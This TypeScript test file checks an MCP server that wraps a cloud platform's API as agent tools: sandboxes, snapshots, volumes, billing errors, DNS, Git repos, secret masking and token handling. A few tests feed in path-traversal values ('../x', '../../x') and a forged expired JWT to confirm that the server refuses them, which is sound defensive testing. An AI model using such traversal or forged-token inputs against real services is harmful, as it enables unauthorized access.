    const result = await invoke('secrets_list', { project: 'p1', service: 'web' });
    expect(JSON.stringify(result)).not.toContain('fixture-private-value');
    expect(texts(result)).toContain('***');
    reply = () => ({ body: { revision: 1 } });
    await invoke('secrets_set', { project: 'p1', service: 'web', values: { DATABASE_URL: '${{postgres.DATABASE_URL}}' } });
    expect(writes()[0].body).toEqual({ secrets: { services: { web: { DATABASE_URL: '${{postgres.DATABASE_URL}}' } } } });
  });
  it('keeps the two HTTP callers tokens separate', async () => {
    await httpClient.callTool({ name: 'workspace_list', arguments: {} });
    await invoke('workspace_list');
    expect(calls.map((call) => call.auth)).toEqual(['Bearer liz_http_fixture', 'Bearer liz_fixture']);
  });
  it('returns API errors as tool errors without a stack trace', async () => {
    reply = () => ({ status: 409, body: { error: 'Name already taken' } });
    const result = await invoke('workspace_create', { name: 'demo' });
    expect(result.isError).toBe(true);
    expect(texts(result)).toBe('Name already taken');
  });
  it('a 402 on a create gives the agent the sentence and the link to open', async () => {
    const body = {
      error: 'INSUFFICIENT_CREDITS', code: 'PAYMENT_REQUIRED', status: 'trial_available',
      message: 'Start your 7-day Pro trial with $5 in credits to deploy. No charge today, then $19/month.',
      subscribeUrl: 'https://lizard.build/profile/account-billing?subscribe=1', billingUrl: 'https://lizard.build/profile/account-billing',
    };
    reply = () => ({ status: 402, body });
    for (const [name, args] of [
      ['service_create', { project: 'demo', name: 'web', region: 'eu', repoUrl: 'https://github.com/example/app' }],
      ['addon_create', { project: 'demo', name: 'db', type: 'postgres', region: 'eu' }],
      ['template_deploy', { template: 'demo', workspaceId: 'w1', projectName: 'copy' }],
    ] as const) {
      const result: any = await invoke(name, args);
      expect(result.isError).toBe(true);
      expect(texts(result)).toBe(`${body.message}\nStart the Pro trial: ${body.subscribeUrl}`);
      expect(result.structuredContent).toMatchObject({ error: { status: 402, code: 'PAYMENT_REQUIRED', paymentStatus: 'trial_available', subscribeUrl: body.subscribeUrl } });
    }
  });
  it('billing_status reads the plan and adds the Billing link', async () => {
    reply = () => ({ body: { plan: 'pro', status: 'trialing', trial: { endsAt: 1, usedCents: 120, remainingCents: 380 }, period: null } });
    const own = await invoke('billing_status');
    expect(own.structuredContent).toMatchObject({ plan: 'pro', status: 'trialing', billingUrl: 'https://lizard.build/profile/account-billing' });
    reply = () => ({ body: { plan: 'payg', status: 'none' } });
    const member = await invoke('billing_status', { workspaceId: 'w 1' });
    expect(member.structuredContent).toMatchObject({ plan: 'payg', notice: expect.stringContaining('November 1, 2026') });
    expect(calls.map((call) => [call.method, call.url])).toEqual([
      ['GET', '/api/billing/subscription'],
      ['GET', '/api/billing/subscription?workspaceId=w+1'],
    ]);
  });
  it('creates a sandbox from a template, size, volume or snapshot', async () => {
    reply = () => ({ body: { id: 's1', status: 'running', size: 'medium' } });
    const created = await invoke('sandbox_create', { project: 'demo', template: 'base', size: 'medium', region: 'eu', volume: 'data', lifetimeMs: 3600000, confirm: true });
    expect(created.structuredContent).toMatchObject({ sandboxId: 's1', size: 'medium', workdir: '/workspace' });
    await invoke('sandbox_create', { project: 'demo', snapshotId: 'snap1', volume: 'fcv-V1StGXR8_Z5jdHi6', confirm: true });
    await invoke('sandbox_create', { project: 'demo', snapshotId: 'snap1', size: 'large', confirm: true });
    expect(writes().map((w) => w.body)).toEqual([
      { template: 'base', projectId: 'p1', size: 'medium', timeoutMs: 3600000, region: 'eu', volumeName: 'data', metadata: { integration: 'lizard-mcp' } },
      { snapshotId: 'snap1', projectId: 'p1', timeoutMs: 300000, volumeId: 'fcv-V1StGXR8_Z5jdHi6', metadata: { integration: 'lizard-mcp' } },
      { snapshotId: 'snap1', projectId: 'p1', timeoutMs: 300000, size: 'large', metadata: { integration: 'lizard-mcp' } },
    ]);
    calls = [];
    expect((await invoke('sandbox_create', { project: 'demo', lifetimeMs: 86400001, confirm: true })).isError).toBe(true);
    expect(writes()).toEqual([]);
  });
  it('creates a Mini sandbox and passes on the server refusing it for a template', async () => {
    reply = () => ({ body: { sandboxId: 's1', size: 'mini' } });
    const created = await invoke('sandbox_create', { project: 'demo', template: 'claude', size: 'mini', confirm: true });
    expect(created.structuredContent).toMatchObject({ sandboxId: 's1', size: 'mini' });
    expect(writes().map((w) => w.body)).toEqual([
      { template: 'claude', projectId: 'p1', size: 'mini', timeoutMs: 300000, region: 'us-east-1', metadata: { integration: 'lizard-mcp' } },
    ]);
    reply = () => ({ status: 400, body: { error: "Size 'mini' is not available for template 'desktop' in region 'us-east-1'", code: 'SANDBOX_SIZE_NOT_ALLOWED' } });
    const refused = await invoke('sandbox_create', { project: 'demo', template: 'desktop', size: 'mini', confirm: true });
    expect(refused.isError).toBe(true);
    expect(texts(refused)).toContain("Size 'mini' is not available for template 'desktop'");
    expect(refused.structuredContent).toMatchObject({ error: { status: 400, code: 'SANDBOX_SIZE_NOT_ALLOWED' } });
    expect((await invoke('sandbox_create', { project: 'demo', size: 'tiny', confirm: true })).isError).toBe(true);
  });
  it('creates Nano and Big sandboxes', async () => {
    for (const [template, size] of [['codex', 'nano'], ['desktop', 'big']] as const) {
      calls = [];
      reply = () => ({ body: { sandboxId: 's1', size } });
      const created = await invoke('sandbox_create', { project: 'demo', template, size, confirm: true });
      expect(created.structuredContent).toMatchObject({ sandboxId: 's1', size });
      expect(writes().map((w) => w.body)).toEqual([
        { template, projectId: 'p1', size, timeoutMs: 300000, region: 'us-east-1', metadata: { integration: 'lizard-mcp' } },
      ]);
    }
  });
  it('pauses and resumes a sandbox and waits for the state', async () => {
    let state = 'running';
    reply = (call) => {
      if (call.method === 'POST' && call.url.endsWith('/pause')) { state = 'paused'; return { body: { id: 's1', status: 'pausing' } }; }
      if (call.method === 'POST' && call.url.endsWith('/resume')) { state = 'running'; return { body: { id: 's1', status: 'resuming' } }; }
      return { body: { id: 's1', status: state } };
    };
    expect((await invoke('sandbox_pause', { sandboxId: 's1' })).structuredContent).toMatchObject({ status: 'paused' });
    expect((await invoke('sandbox_resume', { sandboxId: 's1' })).structuredContent).toMatchObject({ status: 'running' });
    expect(writes().map((w) => `${w.method} ${w.url}`)).toEqual(['POST /api/sandboxes/s1/pause', 'POST /api/sandboxes/s1/resume']);
  });
  it('snapshots, lists, forks, exposes and extends sandboxes', async () => {
    reply = (call) => {
      if (call.url === '/api/sandboxes/s1/snapshot') return { body: { id: 'snap1', status: 'processing' } };
      if (call.url === '/api/sandbox-snapshots/snap1') return { body: { id: 'snap1', status: 'ready' } };
      if (call.url === '/api/sandboxes/s1/fork') return { body: [{ sandbox: { id: 's2' } }, { error: 'WORKSPACE_SANDBOX_LIMIT' }] };
      if (call.url === '/api/sandboxes/s1/expose/3000' && call.method === 'POST') return { body: { hostname: 'h', url: 'https://h', port: 3000 } };
      return { body: [] };
    };
    expect((await invoke('sandbox_snapshot', { sandboxId: 's1', name: 'base' })).structuredContent).toMatchObject({ id: 'snap1', status: 'ready' });
    await invoke('sandbox_snapshot_list', { project: 'demo' });
    expect((await invoke('sandbox_fork', { sandboxId: 's1', count: 2 })).isError).toBe(true); // no confirm
    expect((await invoke('sandbox_fork', { sandboxId: 's1', count: 2, confirm: true })).structuredContent).toMatchObject({ started: 1, failed: 1 });
    expect((await invoke('sandbox_expose_port', { sandboxId: 's1', port: 3000 })).structuredContent).toMatchObject({ url: 'https://h' });
    await invoke('sandbox_unexpose_port', { sandboxId: 's1', port: 3000 });
    await invoke('sandbox_set_timeout', { sandboxId: 's1', lifetimeMs: 600000 });
    await invoke('sandbox_list_files', { sandboxId: 's1', path: 'src' });
    await invoke('sandbox_snapshot_delete', { snapshotId: 'snap1', confirm: true });
    expect(calls.map((c) => `${c.method} ${c.url}`)).toEqual([
      'POST /api/sandboxes/s1/snapshot', 'GET /api/sandbox-snapshots/snap1',
      'GET /api/projects', 'GET /api/projects/p1/snapshots',
      'POST /api/sandboxes/s1/fork',
      'POST /api/sandboxes/s1/expose/3000', 'DELETE /api/sandboxes/s1/expose/3000',
      'POST /api/sandboxes/s1/timeout',
      'GET /api/sandboxes/s1/files/list?path=%2Fworkspace%2Fsrc',
      'DELETE /api/sandbox-snapshots/snap1',
    ]);
    expect(writes().find((w) => w.url.endsWith('/snapshot'))?.body).toEqual({ name: 'base' });
    expect(writes().find((w) => w.url.endsWith('/fork'))?.body).toEqual({ count: 2 });
    expect(writes().find((w) => w.url.endsWith('/timeout'))?.body).toEqual({ timeoutMs: 600000 });
  });
  it('takes account-wide snapshots and turns account-wide on and off', async () => {
    reply = (call) => {
      if (call.url === '/api/sandboxes/s1/snapshot') return { body: { id: 'snap1', status: 'processing', accountWide: true } };
      if (call.method === 'PATCH') return { body: { id: 'snap1', status: 'ready', accountWide: call.body?.accountWide } };
      return { body: { id: 'snap1', status: 'ready', accountWide: true } };
    };
    const tools = (await client.listTools()).tools;
    expect(tools.find((t) => t.name === 'sandbox_snapshot')?.description).toContain('unless accountWide is true');
    expect(tools.find((t) => t.name === 'sandbox_create')?.description).toContain('account-wide snapshot of any project');
    expect((await invoke('sandbox_snapshot', { sandboxId: 's1', name: 'base', accountWide: true })).structuredContent).toMatchObject({ id: 'snap1', accountWide: true });
    await invoke('sandbox_snapshot', { sandboxId: 's1', name: 'base', accountWide: false });
    expect((await invoke('sandbox_snapshot_update', { snapshotId: 'snap1', accountWide: false })).structuredContent).toMatchObject({ accountWide: false });
    await invoke('sandbox_snapshot_update', { snapshotId: 'snap1', accountWide: true });
    expect((await invoke('sandbox_snapshot_update', { snapshotId: 'snap1' })).isError).toBe(true); // accountWide is required
    expect((await invoke('sandbox_snapshot_update', { snapshotId: '../x', accountWide: true })).isError).toBe(true);
    expect(writes().map((w) => `${w.method} ${w.url} ${JSON.stringify(w.body)}`)).toEqual([
      'POST /api/sandboxes/s1/snapshot {"name":"base","accountWide":true}',
      'POST /api/sandboxes/s1/snapshot {"name":"base"}',
      'PATCH /api/sandbox-snapshots/snap1 {"accountWide":false}',
      'PATCH /api/sandbox-snapshots/snap1 {"accountWide":true}',
    ]);
  });
  it('passes refusals of account-wide snapshots through with their code', async () => {
    reply = (call) => call.method === 'PATCH'
      ? { status: 403, body: { code: 'ACCOUNT_SNAPSHOTS_NOT_ALLOWED', error: 'Account-wide snapshots are not available on this account' } }
      : call.url === '/api/sandboxes' ? { status: 403, body: { code: 'SNAPSHOT_SCOPE', error: 'This snapshot belongs to another account' } }
      : { body: [project] };
    const refused = await invoke('sandbox_snapshot_update', { snapshotId: 'snap1', accountWide: true });
    expect(refused.isError).toBe(true);
    expect(refused.structuredContent).toMatchObject({ error: { status: 403, code: 'ACCOUNT_SNAPSHOTS_NOT_ALLOWED' } });
    const other = await invoke('sandbox_create', { project: 'demo', snapshotId: 'snap1', confirm: true });
    expect(other.isError).toBe(true);
    expect(other.structuredContent).toMatchObject({ error: { status: 403, code: 'SNAPSHOT_SCOPE' } });
  });
  it('keeps snapshots to their own project: no scope input, and an old client that sends one still works', async () => {
    reply = (call) => call.method === 'POST' ? { body: { id: 'snap1', status: 'processing' } } : { body: { id: 'snap1', status: 'ready' } };
    const tools = (await client.listTools()).tools;
    const snapshot = tools.find((t) => t.name === 'sandbox_snapshot');
    expect(Object.keys(snapshot?.inputSchema.properties ?? {})).toEqual(['sandboxId', 'name', 'accountWide']);
    expect(snapshot?.inputSchema.additionalProperties).not.toBe(false);
    expect(snapshot?.description).toContain('restores only in its own project');
    expect(snapshot?.description).not.toMatch(/scope|any of your projects/);
    expect(tools.find((t) => t.name === 'sandbox_create')?.description).toContain('a snapshot of another project is refused');
    for (const scope of ['user', 'workspace', 'project']) {
      const result = await invoke('sandbox_snapshot', { sandboxId: 's1', name: 'base', scope });
      expect(result.isError, scope).not.toBe(true);
      expect(result.structuredContent).toMatchObject({ id: 'snap1', status: 'ready' });
    }
    expect(writes().map((w) => w.body)).toEqual([{ name: 'base' }, { name: 'base' }, { name: 'base' }]);
  });
  it('creates, resizes and deletes volumes, and refuses to delete an attached one', async () => {
    reply = (call) => {
      if (call.url.startsWith('/api/projects/p1/volume-limits')) return { body: { minSizeGb: 1, maxSizeGb: 100, defaultSizeGb: 5 } };
      if (call.method === 'GET' && call.url.startsWith('/api/projects/p1/volumes')) return { body: [{ id: 'v1', name: 'data', sizeGb: 5 }, { id: 'v2', name: 'busy', sizeGb: 5, attachedTo: 's9' }] };
      if (call.method === 'PATCH') return { status: 400, body: { error: 'Volumes cannot shrink', code: 'volume_shrink_unsupported' } };
      return { body: { ok: true } };
    };
    await invoke('volume_create', { project: 'demo', name: 'data', region: 'eu' });
    await invoke('volume_create', { project: 'demo', name: 'files', service: 'web' });
    const shrink = await invoke('volume_resize', { project: 'demo', volume: 'data', sizeGb: 1 });
    expect(texts(shrink)).toContain('volume_shrink_unsupported');
    expect((await invoke('volume_delete', { project: 'demo', volume: 'busy', confirm: true })).isError).toBe(true);
    await invoke('volume_delete', { project: 'demo', volume: 'v1', confirm: true });
    reply = (call) => call.url === '/api/apps/a1/volumes' ? { body: [{ id: 'kv1', name: 'files', sizeGb: 5 }] } : { body: { ok: true } };
    await invoke('volume_delete', { project: 'demo', service: 'web', volume: 'files', confirm: true });
    expect(writes().map((w) => [w.method, w.url, w.body])).toEqual([
      ['POST', '/api/projects/p1/volumes?workspaceId=w1', { name: 'data', sizeGb: 5, region: 'eu' }],
      ['POST', '/api/apps/a1/volumes', { name: 'files', sizeGb: 5, mountPath: '/data' }],
      ['PATCH', '/api/projects/p1/volumes/data?workspaceId=w1', { sizeGb: 1 }],
      ['DELETE', '/api/projects/p1/volumes/data?workspaceId=w1', undefined],
      ['DELETE', '/api/apps/a1/volumes/kv1', undefined],
      ['DELETE', '/api/projects/p1/k8s-volumes/kv1?workspaceId=w1', undefined],
    ]);
    expect((await client.listTools()).tools.find((t) => t.name === 'volume_resize')?.description).toContain('cannot shrink');
  });
  it('creates, attaches, detaches and deletes shared volumes, and refuses to delete a mounted one', async () => {
    reply = (call) => call.method === 'GET' && call.url === '/api/shared-volumes?projectId=p1'
      ? { body: { volumes: [{ id: 'sv1', name: 'team', sizeGb: 5, attachments: [] }, { id: 'sv2', name: 'busy', sizeGb: 5, attachments: [{ sandboxId: 's9', path: '/mnt/b' }] }] } }
      : { body: { ok: true } };
    await invoke('shared_volume_create', { project: 'demo', name: 'team', sizeGb: 5 });
    await invoke('shared_volume_attach', { project: 'demo', volume: 'team', sandboxId: 's1', path: '/mnt/team', readOnly: true });
    await invoke('shared_volume_detach', { project: 'demo', volume: 'sv1', sandboxId: 's1' });
    const busy = await invoke('shared_volume_delete', { project: 'demo', volume: 'busy', confirm: true });
    expect(busy.isError).toBe(true);
    expect(texts(busy)).toContain('s9');
    expect((await invoke('shared_volume_delete', { project: 'demo', volume: 'team' })).isError).toBe(true);
    await invoke('shared_volume_delete', { project: 'demo', volume: 'team', confirm: true });
    expect(writes().map((w) => [w.method, w.url, w.body])).toEqual([
      ['POST', '/api/shared-volumes', { projectId: 'p1', name: 'team', sizeGb: 5, region: 'us-east-1' }],
      ['POST', '/api/sandboxes/s1/shared-volumes', { volumeId: 'sv1', path: '/mnt/team', readOnly: true }],
      ['DELETE', '/api/sandboxes/s1/shared-volumes/sv1', undefined],
      ['DELETE', '/api/shared-volumes/sv1', undefined],
    ]);
  });
  it('reads and sets workspace limits and resale prices, and deletes only empty workspaces', async () => {
    reply = (call) => call.url.endsWith('/resale-pricing') && call.method === 'GET'
      ? { body: { enabled: true, multipliers: { cpu: 2, memory: 2, storage: 1, egress: 1, objectStorage: 1, sandbox: 3 } } }
      : { body: { ok: true } };
    await invoke('workspace_limits_get', { workspaceId: 'w1' });
    await invoke('workspace_limits_set', { workspaceId: 'w1', maxRunningSandboxes: 5, maxCpuVcpus: null });
    expect((await invoke('workspace_limits_set', { workspaceId: 'w1' })).isError).toBe(true);
    await invoke('workspace_resale_pricing_get', { workspaceId: 'w1' });
    await invoke('workspace_resale_pricing_set', { workspaceId: 'w1', sandbox: 5 });
    await invoke('workspace_resale_pricing_set', { workspaceId: 'w1', off: true });
    expect((await invoke('workspace_delete', { workspaceId: 'w1' })).isError).toBe(true);
    await invoke('workspace_delete', { workspaceId: 'w1', confirm: true });
    expect(writes().map((w) => [w.method, w.url, w.body])).toEqual([
      ['PUT', '/api/workspaces/w1/limits', { maxRunningSandboxes: 5, maxCpuVcpus: null }],
      ['PUT', '/api/workspaces/w1/resale-pricing', { cpu: 2, memory: 2, storage: 1, egress: 1, objectStorage: 1, sandbox: 5 }],
      ['PUT', '/api/workspaces/w1/resale-pricing', {}],
      ['DELETE', '/api/workspaces/w1?requireEmpty=true', undefined],
    ]);
  });
  it('tells the agent what project_delete removes at once', async () => {
    const tool = (await client.listTools()).tools.find((t) => t.name === 'project_delete');
    expect(tool?.description).toContain('sandboxes, their volumes and snapshots are deleted at once');
  });
  it('sets DNS on a bought domain and refuses to replace records without force', async () => {
    const order = { id: 'o1', domain: 'example.com', status: 'registered', appId: null, expiresAt: null };
    reply = (call) => {
      if (call.url === '/api/domains/orders') return { body: { orders: [order] } };
      if (call.url === '/api/domains/orders/o1/dns' && call.method === 'GET') return { body: { version: 'v1', records: [{ name: 'api', type: 'A', value: '1.2.3.4', ttl: 1800 }, { name: '@', type: 'URL', value: 'http://www.example.com', ttl: 1800 }] } };
      return { body: { ok: true, attached: ['api.example.com'] } };
    };
    const refused = await invoke('domain_attach', { project: 'demo', service: 'web', hostname: 'api.example.com' });
    expect(refused.isError).toBe(true);
    expect(texts(refused)).toContain('api A 1.2.3.4');
    expect(writes()).toEqual([]);
    await invoke('domain_attach', { project: 'demo', service: 'web', hostname: 'api.example.com', force: true });
    await invoke('domain_dns_update', { domain: 'example.com', action: 'set', name: 'mail.example.com', type: 'MX', value: 'mx.example.net' });
    expect((await invoke('domain_dns_update', { domain: 'example.com', action: 'remove', name: 'api' })).isError).toBe(true);
    expect(writes().map((w) => [w.method, w.url, w.body])).toEqual([
      ['POST', '/api/domains/orders/o1/connect', { appId: 'a1', hostname: 'api.example.com', force: true }],
      ['PUT', '/api/domains/orders/o1/dns', { version: 'v1', records: [
        { name: 'api', type: 'A', value: '1.2.3.4', ttl: 1800 }, { name: '@', type: 'URL', value: 'http://www.example.com', ttl: 1800 },
        { name: 'mail', type: 'MX', value: 'mx.example.net', ttl: 1800, priority: 10 },
      ] }],
    ]);
  });
  it('explains that an API key cannot change bought-domain DNS', async () => {
    reply = (call) => {
      if (call.url === '/api/domains/orders') return { body: { orders: [{ id: 'o1', domain: 'example.com', status: 'registered' }] } };
      if (call.method === 'GET') return { body: { version: 'v1', records: [] } };
      return { status: 401, body: { error: 'Sign in required' } };
    };
    const result = await invoke('domain_dns_update', { domain: 'example.com', action: 'add', name: '@', type: 'TXT', value: 'hello' });
    expect(result.isError).toBe(true);
    expect(texts(result)).toContain('API key can read');
  });
  it('maps Lizard Git and GitHub repo forms for service_create', async () => {
    reply = () => ({ body: { id: 'a2' } });
    await invoke('service_create', { project: 'demo', name: 'site', region: 'eu', repoUrl: 'lizard:me/site' });
    await invoke('service_create', { project: 'demo', name: 'api', region: 'eu', repoUrl: 'me/api' });
    expect(writes().map((w) => w.body.repoUrl)).toEqual(['https://lizard.build/git/me/site', 'https://github.com/me/api']);
  });
  it('talks to Lizard Git with the caller token and never follows path tricks', async () => {
    reply = (call) => {
      if (call.url.startsWith('/git/api/repos?')) return { body: [{ owner: 'fixture', name: 'app' }] };
      if (call.url === '/git/api/repos' && call.method === 'POST') return { body: { owner: 'fixture', name: 'app' } };
      if (call.url === '/git/api/repos/fixture/app/actions/runs/1') return { body: { number: 1, status: 'failure', jobs: [{ id: 7, name: 'test' }] } };
      if (call.url === '/git/api/repos/fixture/app/actions/jobs/7/log.txt') return { text: 'x'.repeat(70000) + 'boom' };
      return { body: { ok: true } };
    };
    await invoke('repo_list');
    const created = await invoke('repo_create', { name: 'app', readme: true });
    expect(created.structuredContent).toMatchObject({ repo: 'fixture/app', url: expect.stringMatching(/\/git\/fixture\/app$/) });
    await invoke('repo_commit', { repo: 'fixture/app', branch: 'main', message: 'Add', files: [{ path: 'a.txt', content: 'hi' }], idempotencyKey: 'k1', confirm: true });
    await invoke('pr_create', { repo: 'fixture/app', title: 'T', head: 'feature', draft: true });
    await invoke('pr_merge', { repo: 'fixture/app', number: 2, method: 'squash', deleteBranch: true, confirm: true });
    const run = await invoke('ci_run_show', { repo: 'fixture/app', number: 1, logs: true });
    const log = (run.structuredContent as any).logs.test;
    expect(log.truncated).toBe(true);
    expect(log.text.endsWith('boom')).toBe(true);
    expect((await invoke('repo_show', { repo: '../x' })).isError).toBe(true);
    expect((await invoke('repo_read_file', { repo: 'fixture/app', path: '../../x' })).isError).not.toBe(true); // path goes in the query, not the URL path
    expect(calls.filter((c) => c.url.startsWith('/git/')).every((c) => c.auth === 'Bearer liz_fixture')).toBe(true);
    expect(writes().map((w) => [w.method, w.url, w.body])).toEqual([
      ['POST', '/git/api/repos', { name: 'app', private: true, readme: true }],
      ['POST', '/git/api/repos/fixture/app/commits', { branch: 'main', message: 'Add', files: [{ path: 'a.txt', content: 'hi' }] }],
      ['POST', '/git/api/repos/fixture/app/issues', { title: 'T', head: 'feature', draft: true }],
      ['POST', '/git/api/repos/fixture/app/pulls/2/merge', { method: 'squash', deleteBranch: true }],
    ]);
    expect(calls.find((c) => c.url.startsWith('/git/api/repos?'))?.url).toBe('/git/api/repos?member=fixture');
  });
  it('allows discovery without a stdio token and explains auth when calling a tool', async () => {
    const anonymous = makeClient();
    try {
      await anonymous.connect(new StdioClientTransport({ command: process.execPath, args: ['--import', 'tsx', 'src/stdio.ts'], cwd: process.cwd(), env: { ...env(), LIZARD_TOKEN: '', LIZARD_API_KEY: '' }, stderr: 'pipe' }));
      expect((await anonymous.listTools()).tools).toHaveLength(113);
      expect(texts(await anonymous.callTool({ name: 'whoami', arguments: {} }))).toContain('No Lizard API key');
    } finally { await anonymous.close(); }
  });
  it.each([401, 403])('turns platform auth %s into a 401 OAuth challenge', async (status) => {
    authStatus = status;
    const response = await fetch(mcpUrl, { method: 'POST', headers: { Authorization: 'Bearer invalid', 'Content-Type': 'application/json' }, body: '{}' });
    expect(response.status).toBe(401);
    expect(response.headers.get('www-authenticate')).toContain('invalid_token');
    const metadataUrl = response.headers.get('www-authenticate')!.match(/resource_metadata="([^"]+)"/)![1];
    expect((await fetch(metadataUrl)).status).toBe(200);
  });
  it('rejects an expired JWT even if the upstream user lookup succeeds', async () => {
    const expired = `e30.${Buffer.from(JSON.stringify({ exp: 1 })).toString('base64url')}.signature`;
    const response = await fetch(mcpUrl, { method: 'POST', headers: { Authorization: `Bearer ${expired}`, 'Content-Type': 'application/json' }, body: '{}' });
    expect(response.status).toBe(401);
  });
  it('keeps upstream outages distinct from invalid credentials', async () => {
    authStatus = 503;
    const response = await fetch(mcpUrl, { method: 'POST', headers: { Authorization: 'Bearer valid', 'Content-Type': 'application/json' }, body: '{}' });
    expect(response.status).toBe(500);
  });
});
